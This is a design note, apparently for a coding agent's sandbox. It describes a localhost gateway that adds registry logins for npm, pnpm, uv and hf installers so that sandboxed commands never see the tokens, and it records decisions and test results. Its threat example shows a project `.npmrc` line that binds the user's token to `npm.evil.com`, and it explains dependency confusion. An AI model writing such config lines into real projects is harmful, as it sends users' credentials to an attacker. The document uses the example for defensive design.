---
title: Private registries and their logins
kind: concept
status: active
created: 2026-12-27
updated: 2026-12-27
related: [infrastructure_plugins_concept.md, shell_permissions_concept.md]
---
# Private registries and their logins

Status: agreed on 2026-12-27 (Q1 to Q4 decided). Phases 1, 2 and 4 and the uv part of phase 3 are built, for macOS and Linux, and wait for review; pip
and hf are not done.

## The problem

Installers run in the sandbox with the network on and every login hidden, so a registry that needs a token fails. The alternatives today
are both worse: the user approves the line, and it runs outside the sandbox with every login; or, for `hf download`, a plugin
lets it run outside. Handing the token to the sandboxed command is no solution either: `npm ci` runs install scripts, pnpm
loads `.pnpmfile.cjs`, and a source distribution runs its build. With the network on, that code could send the token anywhere.

## Proposal in short

**The command gets a route to the registry, not the login.** The harness runs a small gateway outside the sandbox, on
localhost. A sandboxed command reaches the gateway and nothing else. For each request the gateway

1. refuses a host that is not on the list of this session;
2. removes any login the client sent, and adds the one that belongs to this host, if there is one;
3. lets through GET and HEAD, and only those other requests that a plugin lists (`npm audit` is a POST);
4. passes redirects back, so the login never follows one to a storage host.

This is a third kind of access next to `network`: **`registries`**. Installers and lookups (`npm view`, `npm audit`, `hf download`)
get it instead of the open network, which also makes them safer than now for public packages.

## How it is general

The gateway knows hosts and headers, not tools. What differs per tool is data, in the plugin format of
[infrastructure_plugins_concept.md](infrastructure_plugins_concept.md):

| | npm, pnpm | uv, pip | hf |
|---|---|---|---|
| Public hosts | `registry.npmjs.org` | `pypi.org`, `files.pythonhosted.org` | `huggingface.co`, its storage hosts |
| Where a login is | `//HOST/:_authToken` in `.npmrc` | URL, netrc, `UV_INDEX_<NAME>_USERNAME`/`_PASSWORD`, uv's store, keyring | token file, `HF_TOKEN` |
| Header | Bearer or Basic | Basic | Bearer |
| Settings that are not secret | `@scope:registry=` | index names and URLs | `HF_ENDPOINT` |
| Requests besides GET | audit | none | to be listed |

A new registry (cargo, a Go proxy, Artifactory) is a new entry. A company's registry is not a plugin but a binding of the user: this
host, this login. A login that has to be renewed (CodeArtifact, Artifact Registry) is a command that the harness runs outside, and
belongs to phase 3 of the plugins proposal.

**Why a proxy that opens TLS, and not only other base URLs.** Every tool takes a base URL (`npm_config_registry`, `UV_DEFAULT_INDEX`,
`HF_ENDPOINT`), which would need no certificate. But lockfiles hold absolute URLs: `uv.lock` names `files.pythonhosted.org`,
`package-lock.json` the registry of each package. `HTTPS_PROXY` covers those. The certificate authority is made per session, its key
stays in the harness, and only sandboxed commands are told to trust it. Base URLs remain the fallback for a tool that does not take it.

## Configuration files with a login in them

The user's concern (2026-12-27): with `pip.conf` or `.npmrc` hidden, the rest of the file is missing too. Rules:

1. **The content decides, not the name.** A file without a literal secret stays readable. `_authToken=${NPM_TOKEN}` is not one.
   That covers most `.npmrc` files that are committed, and most `pip.conf`.
2. **A file with a secret stays hidden, and the command gets a cleaned copy.** The harness writes it to the sandbox's temporary directory
   when the command starts, without the login, and a variable in the environment of that command names it.
   The gateway adds the login.
3. **The real file is never changed, moved or put back.** So there is no moment in which it is wrong, two commands at once do not
   disturb each other, and a crash leaves nothing to repair. The command cannot write the copy.
4. **A file that cannot be parsed stops the command with a message** that names it. Never go on without the settings.

Tried with the real files unreadable, by which registry was asked:

| | nothing done | with the copy |
|---|---|---|
| npm, home `.npmrc` | public one, silently | right one, `npm_config_userconfig` |
| npm and pnpm, project `.npmrc` | public one, silently | right one, `npm_config_userconfig` |
| pip, `pip.conf` | public one, silently | right one, `PIP_CONFIG_FILE` |
| uv, `uv.toml` | none | right one, `UV_CONFIG_FILE` |

Remaining differences from the real file:

- A command that writes its configuration (`npm config set`) fails in the sandbox and is asked for.
- Home and project file become one copy, so the merge has to keep the order in which the tool reads them.
- `UV_CONFIG_FILE` hides the `[tool.uv]` section of a project's `pyproject.toml` (tried), so the copy for uv holds both.

## What was tried

Sandbox as for `npm test` (localhost only, no network), stand-in private registry that answers 401 without its token:

| Command | Result |
|---|---|
| `npm view next`, public | works |
| `npm ci` with a private package in the lockfile | works, login added by the gateway |
| `npm view @corp/x`, `pnpm add @corp/x`, scope given by a config without the token | works |
| `uv sync`, `uv sync --frozen` | works once the sandbox allows the service `com.apple.SystemConfiguration.configd`; without it uv panics |
| `hf download` of a public file | works with `HF_HUB_DISABLE_XET=1` and `us.aws.cdn.hf.co` listed; the Xet client did not accept the certificate |
| `pip download` | **fails**: pip checks certificates with macOS, whose service is closed. To try: its older certificate option, or a base URL |
| `curl https://example.com`; the same past the proxy; a name lookup | refused; no route; no route |

A login was only tried for npm and pnpm, not for uv or hf.

Two findings that matter whatever is decided:

- **A hidden `.npmrc` can send a private name to the public registry.** With `@corp:registry=` in the hidden file, `npm view @corp/x` asked
  `registry.npmjs.org`. That tells a stranger the name, and for an install without a lockfile it is how dependency confusion works.
  So the settings that are not secret have to be passed on (section above).
- **Login files that are not on the credential list today:** uv's store (`~/.local/share/uv/credentials/`), `pip.conf`, pnpm's own
  `rc` and `auth.ini`, `~/.yarnrc.yml`, `~/.config/uv/uv.toml`.

## Limits

- Code that runs during an install can use the route: read private packages the login can read, and put data into a request to a listed
  host. It cannot get the token or reach another host.
- The gateway sees the traffic in the clear and holds logins, so it must not log headers, and the trace gets only host, method and result.
- Other programs on this machine could use the port. The address therefore holds a password made per session.
- Tools that bring their own certificates or ignore `HTTPS_PROXY` do not work and need an entry of their own.
- `git+ssh` dependencies are not covered. Git over HTTPS could be, later.
- Publishing is not covered: it stays a question, and runs outside.

## Questions

### Q1: Gateway, or the login of one registry in the sandbox [done]

Decided by the user on 2026-12-27: the gateway. The other way (an environment variable with one token) is much less work, but any install script can
then send that token away, unless the network is limited to listed hosts, which needs most of the gateway anyway.

### Q2: Which file may bind a login to a host [done]

Example. `~/.npmrc` says `//npm.corp.com/:_authToken=abc`: the user wrote that, so the gateway sends `abc` to `npm.corp.com`. Now
a project's `.npmrc`, from a cloned repository or edited by the agent, says `//npm.evil.com/:_authToken=${CORP_TOKEN}`, and `CORP_TOKEN` is set in the
user's shell. npm would send the token to `npm.evil.com`. The harness cannot tell this from a project that rightly says
`//npm.corp.com/:_authToken=${CORP_TOKEN}`, the usual form in a team's repository.

Decided by the user on 2026-12-27: what the home directory says counts at once. For a project file the user is asked once, "Send `CORP_TOKEN` to `npm.corp.com`
for this project?", and the answer is kept in a file outside the workspace. Another host or another variable is a new question.

### Q3: Which hosts are open without a question [done]

Decided by the user on 2026-12-27: the public hosts of the plugins and those bound under Q2.

### Q4: What happens to installers that need another host [done]

Decided by the user on 2026-12-27: common trusted domains are open, and any other host is asked for by name. The list is part of the policy
and names hosts exactly, such as `github.com`, `release-assets.githubusercontent.com`, `nodejs.org`. They get GET and HEAD, and no login. Storage where
anybody can rent a name (`*.amazonaws.com`, `*.cloudfront.net`) is not on it, since its owner can read what a request says.

## Phases

### Phase 1: close the gaps [review]

- [ ] [review] the login files named above on the credential list, while a login is written out in them
- [ ] [review] files without a literal secret stay readable; cleaned copies of the others for npm, pnpm, pip and uv

### Phase 2: gateway for npm and pnpm [review]

- [ ] [review] gateway with host list, methods, logins and a password; a question for other hosts and for logins that a project names
- [ ] [review] access `registries` in place of `network` for installers, with `npm view` and the audits
- [ ] [review] tests with a stand-in registry: the token shows up neither in the environment, the files nor the trace

As built (2026-12-27): `permissions/registries.py` (reads settings), `runtime/registries.py` (copies and route of one command),
`runtime/gateway.py`, section `access.gateway` of `commands.yaml`, `tests/test_registries.py`. Tried with npm, pnpm, yarn 1 and uv against a stand-in
registry with TLS, and with the public ones.

- **Hosts are in `commands.yaml`, not in a plugin:** npm and uv are programs of the core tables, which a plugin cannot describe.
- **A route is for one command.** Its password is in a file that only this command can read, and ends with it.
- **A variable with a login** (`CORP_TOKEN`) has the value `held-by-the-harness` in a command with a route.
- **netrc and uv's store** hold logins for any purpose. One is only used for a host that a setting of the user names as registry, or that the user allowed.
- **A public registry with a login in a project file** is asked without it first; the question comes only if the answer is 401, 403 or 404.
- **Two project files of npm with a login that contradict each other** stop the command, since one copy cannot be both.
- **Project settings of uv that differ between directories** stop uv, and only uv, if a login is in one of uv's files. Relative paths in uv's settings are not adjusted in the copy (not tried).
- **A settings file that gets a login during a session** is hidden from the next session on.
- **A company's proxy and certificates** are taken from the environment and the `cafile` of `~/.npmrc`; not tried with a real one.
- **With the network allowed as well** a command runs without the gateway, and so without logins.
- Berry (yarn 2 and later) is not supported: a `.yarnrc.yml` with a token is hidden, and nothing replaces it.

Built with it, for fewer questions about lookups:

- **pnpm in the sandbox** used to fetch its latest version, since corepack found an empty cache. It now sees what is installed.
- **`echo "x=$?"`** counted as setting a variable; the parse tree decides now.
- **A script that was accepted as a read** may stand next to an installer.
- `node -v`, `npm -v` and `npm ls` are reads. `pnpm ls` and `why` are runners, since pnpm loads `.pnpmfile.cjs` for them.

### Phase 3: uv, pip and hf [doing]

- [ ] [review] uv, with logins from `uv.toml`, `UV_INDEX_<NAME>_PASSWORD`, addresses in variables, netrc and its store
- [ ] pip as an installer, and its check of certificates
- [ ] `hf download` moves into the sandbox; Xet

### Phase 4: Linux [review]

- [ ] [review] the gateway through a Unix socket and a small forwarder inside, since `bwrap` gives a command a loopback of its own
- [ ] [open] `pnpm install` cannot write its store in `~/.local/share/pnpm`

As built (2026-12-27): `runtime/forwarder.py`, `Gateway.open(route, directory)`. The network of the command stays off.

- **The socket is in the directory of the one command** (`prepared`), which no other command sees. The forwarder runs with the Python of the harness,
  listens on port 61234 of the sandbox's loopback, and then becomes the command, which so keeps its exit code and has no child it did not start.
- **No password in the address:** the npm that Debian and Ubuntu package (9.2.0) leaves it out and got a 407. The socket says whose connection it is.
- **A registry on `localhost`** (Verdaccio) is outside the sandbox, so it is asked through the gateway, if a file in the home directory names it.
- **Closed as well with a route:** the logins of other tools, as with the network on.
- **Cost:** about 40 ms for each command with a route, for the start of Python.
- **pnpm's store** (the open item): the sandbox does not let pnpm write there, and pnpm stops, with the open network as well. On macOS it takes another
  store. A store in the sandbox's cache works, but pnpm wants to rebuild a `node_modules` that was made with another one.
- **Landlock is not used:** its rules for the network name ports and not addresses, so the port of the gateway would be open on every host.

Tried with the test suite and with npm and uv: Ubuntu 26.04 (kernel 7.0, `bwrap` 0.11.1, AppArmor's restriction on), and containers of 22.04 (`bwrap` 0.6.1,
npm 8.5.1) and 24.04 (0.9.0, npm 9.2.0) on the same kernel. Yarn 1, and pnpm with another store, on 26.04. Not tried: the kernels
of 22.04 (5.15) and 24.04 (6.8). Nothing used here is newer than those.

### Later [parked]

- Logins that expire, git over HTTPS with a login, cargo and Go
